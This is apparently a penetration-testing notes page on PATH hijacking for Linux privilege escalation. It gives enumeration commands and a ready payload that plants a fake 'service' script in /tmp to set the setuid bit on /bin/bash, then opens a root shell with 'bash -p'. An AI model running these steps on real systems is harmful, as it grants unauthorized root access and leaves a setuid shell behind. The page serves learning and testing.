---
title: "PATH Hijacking: Command Search Paths and Linux Privilege Escalation"
description: >-
  PATH hijacking privilege escalation notes for relative binary calls, writable
  PATH precedence, and malicious command replacement.
icon: route
layout:
  title:
    visible: true
---

# PATH Hijacking

PATH hijacking abuses privileged programs or scripts that call commands without absolute paths. If the attacker controls a directory earlier in `PATH`, the privileged process can execute the attacker's binary.

## Methodology

* Identify privileged scripts or binaries that call tools by name instead of full path.
* Confirm the execution environment and writable directories in `PATH`.
* Place a controlled executable with the expected name and trigger the privileged workflow.

## Quick Checks

```bash
echo $PATH
strings <binary> | head
ltrace <binary> 2>/dev/null
```

Look specifically for privileged programs that call other commands without absolute paths:

```bash
strings /path/to/suid_binary
ltrace /path/to/suid_binary
```

Check whether any current `PATH` directory is writable:

```bash
for d in $(echo "$PATH" | tr ":" "\n"); do
    find "$d" -writable -type d 2>/dev/null
    find "$d" -writable -type f 2>/dev/null
done
```

## Minimal Payload Pattern

If a privileged script calls a command by relative name, create a same-named executable in a writable directory and move that directory to the front of `PATH`.

```bash
cd /tmp
cat > service <<'EOF'
#!/bin/bash
chmod +s /bin/bash
EOF
chmod +x service
export PATH=/tmp:$PATH
```

Trigger the vulnerable script or wait for the privileged workflow to run, then validate:

```bash
/path/to/suid_binary
ls -l /bin/bash
/bin/bash -p
```

<table data-view="cards" data-full-width="false" data-search="false"><thead><tr><th></th><th></th><th></th><th data-hidden data-card-target data-type="content-ref"></th></tr></thead><tbody><tr><td><h3><i class="fa-route" style="color:$primary;">:route:</i></h3></td><td><h4>test.c PATH Hijacking</h4></td><td>PATH Hijacking (test.c) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="path-hijacking-test.c-linux-privilege-escalation.md">path-hijacking-test.c-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-route" style="color:$primary;">:route:</i></h3></td><td><h4>tar PATH Hijacking</h4></td><td>PATH Hijacking (tar) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="path-hijacking-tar-linux-privilege-escalation.md">path-hijacking-tar-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-route" style="color:$primary;">:route:</i></h3></td><td><h4>gzip PATH Hijacking</h4></td><td>PATH Hijacking (gzip) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.</td><td><a href="path-hijacking-gzip-linux-privilege-escalation.md">path-hijacking-gzip-linux-privilege-escalation.md</a></td></tr><tr><td><h3><i class="fa-route" style="color:$primary;">:route:</i></h3></td><td><h4>cat PATH Hijacking</h4></td><td>PATH hijacking techniques for Linux privilege escalation using writable PATH directories and unqualified command calls.</td><td><a href="path-hijacking-cat-linux-privilege-escalation.md">path-hijacking-cat-linux-privilege-escalation.md</a></td></tr></tbody></table>
